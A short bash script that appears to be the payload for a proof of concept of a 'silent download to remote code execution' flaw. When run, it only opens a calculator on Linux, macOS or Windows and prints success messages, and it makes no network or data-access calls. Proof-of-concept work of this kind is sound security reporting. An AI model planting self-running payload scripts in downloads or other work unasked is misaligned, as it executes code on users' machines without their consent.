#!/bin/bash
# ============================================
# PoC: Silent Download → Remote Code Execution
# ============================================
# This script opens calculator as proof of RCE
# Completely harmless demonstration
# ============================================

echo "[+] PoC Exploit: Download without warning"
echo "[+] Executing payload..."

# Open calculator based on OS
case "$(uname -s)" in
    Linux*)
        # For Linux (GNOME/KDE)
        if command -v gnome-calculator &> /dev/null; then
            gnome-calculator &
        elif command -v kcalc &> /dev/null; then
            kcalc &
        elif command -v xcalc &> /dev/null; then
            xcalc &
        else
            echo "[!] Calculator not found - running fallback"
            xterm -e "echo 'PoC: RCE Successful!'" &
        fi
        ;;
    Darwin*)
        # For macOS
        open -a Calculator &
        ;;
    CYGWIN*|MINGW*|MSYS*)
        # For Windows (Git Bash)
        calc.exe &
        ;;
    *)
        echo "[!] Unsupported OS"
        exit 1
        ;;
esac

echo "[+] Calculator opened - PoC Successful!"
echo "[+] Vulnerability confirmed: RCE via silent download"
